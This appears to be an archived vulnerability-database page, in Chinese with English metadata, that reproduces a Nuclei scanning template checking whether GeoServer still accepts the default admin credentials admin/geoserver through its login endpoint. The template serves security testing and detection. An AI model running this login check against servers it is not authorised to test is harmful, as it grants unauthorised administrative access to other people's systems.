---
title: 'geoserver-default-login: Geoserver Admin - Default Login'
cve: ''
severity: 高危
type: ''
vendor: geoserver
product: geoserver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/geoserver/geoserver-default-login.yaml
biupoc_url: https://poc.biu.life/ti/RTRC9hi-iW-xn6NPsoV9ezimpULcRHfpMiwuLSVcmczumYhqIxDt6kqcL-8rlKlWaQFsvf-PPIj3_27xSKROw-Vpy7g
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/geoserver/geoserver-default-login.yaml
- https://docs.geoserver.org/main/en/user/gettingstarted/web-admin-quickstart/
- https://docs.geoserver.org/main/en/user/webadmin/
- https://gis.stackexchange.com/questions/103324/geoserver-password-forgotten
- https://www.geocat.net/docs/geoserver-enterprise/2020.5/productionenterprise/adminpassword.html
- https://github.com/kartoza/docker-geoserver/issues/509
- https://geoserver.geosolutionsgroup.com/edu/en/security/security_overview.html
- https://docs.geoserver.org/2.21.x/en/user/security/webadmin/passwords.html
- https://s4e.io/tools/geoserver-default-login-scanner
- https://discourse.osgeo.org/t/geoserver-users-changing-admin-user-and-password-in-docker-container/49522
---

# geoserver-default-login: Geoserver Admin - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RTRC9hi-iW-xn6NPsoV9ezimpULcRHfpMiwuLSVcmczumYhqIxDt6kqcL-8rlKlWaQFsvf-PPIj3_27xSKROw-Vpy7g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：geoserver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Geoserver default admin credentials were discovered.

## PoC

```yaml
id: geoserver-default-login

info:
  name: Geoserver Admin - Default Login
  author: For3stCo1d,professorabhay,ritikchaddha
  severity: high
  description: Geoserver default admin credentials were discovered.
  reference:
    - http://geoserver.org/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:geoserver:geoserver:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="GeoServer"
    product: geoserver
    vendor: geoserver
  tags: geoserver,default-login,vuln

http:
  - raw:
      - |
        POST /geoserver/j_spring_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{user}}&password={{pass}}
      - |
        GET /geoserver/web/ HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - geoserver
    host-redirects: true
    max-redirects: 2
    matchers:
      - type: dsl
        dsl:
          - "contains(tolower(location_1), '/geoserver/web') && contains(body_2, '<span>admin</span>')"
          - "!contains(tolower(location_1), 'error=true')"
          - 'status_code_1 == 302'
        condition: and
# digest: 4b0a0048304602210097696ea05121d6da25d5352300273d57fb3efaeb60975c3ecbafc96efefbd804022100ec11644d8cbd8fefa22ba1b3a5b7abd09ffb1c156b8869b18ea02e7d522bfb09:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_geoserver-default-login-geoserver-admin-default-login.yaml`](../../pocs/2025/2025_geoserver-default-login-geoserver-admin-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/geoserver/geoserver-default-login.yaml
- https://docs.geoserver.org/main/en/user/gettingstarted/web-admin-quickstart/
- https://docs.geoserver.org/main/en/user/webadmin/
- https://gis.stackexchange.com/questions/103324/geoserver-password-forgotten
- https://www.geocat.net/docs/geoserver-enterprise/2020.5/productionenterprise/adminpassword.html
- https://github.com/kartoza/docker-geoserver/issues/509
- https://geoserver.geosolutionsgroup.com/edu/en/security/security_overview.html
- https://docs.geoserver.org/2.21.x/en/user/security/webadmin/passwords.html
- https://s4e.io/tools/geoserver-default-login-scanner
- https://discourse.osgeo.org/t/geoserver-users-changing-admin-user-and-password-in-docker-container/49522
